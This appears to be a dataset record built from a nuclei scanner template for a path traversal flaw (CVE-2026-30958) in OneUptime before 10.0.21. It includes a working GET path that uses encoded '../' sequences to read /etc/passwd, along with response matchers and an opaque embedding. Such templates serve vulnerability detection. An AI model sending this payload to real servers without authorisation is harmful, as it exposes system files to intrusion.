# Slot: f24e4dc563ff3ffd
## Domain
security/nuclei/high

## Invariant
OneUptime < 10.0.21 - Path Traversal

## Context
tags: cve, cve2026, oneuptime, lfi, path-traversal, vuln, unauth
cwe: CWE-22
provenance: nuclei-templates/http/cves/2026/CVE-2026-30958.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/workflow/docs/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
6eQG9QzpAv//Ag/1DAb9BvECD/MR+iD4+xUL4gHFDPz5/gcK9/v5ChIU9/nx8fEDBQL+/wAE+f4bEgQCBwTOChUHEPL/DPX3/A4cAAD5BgDt/fH5DwT0ERH+/vMYEfIFGvf+f90D7wQOBgDuDP4W8CfcDPgFBvAc/vYd5gcBEhEBHg0I+gYDBvT//+7qAAf7CBD5BAPp9A7j//L/CwjwEwLp+icD2Q8T//f+9AHyBg/6E/cW//kECgwA5/QPC+vy9fn4/P0TCPQmAPwL6vTx4/7x+fEPA+78+vsYBt8D9Zv67/T28/79/QUPDPHs+/8QCPUQAe309/UFMgP8/w8LD+P9/QsGBwH3/QPoAPUR/hYIC/0EEAzn/Qf8//4ICv8QCQTjGPb4FPf8/QznCPQICAEBAe38AgMT///o+O4SAJ8BFgXy+RDr6v78Ewb7AQ0VBwb2Ews67PgT+gQOCeoBIf0FAwoJA+/3DgcNAeAN/f7z9w74DQwgA/T2+gcBEQ30

## Metadata
- source: marked
- severity: high
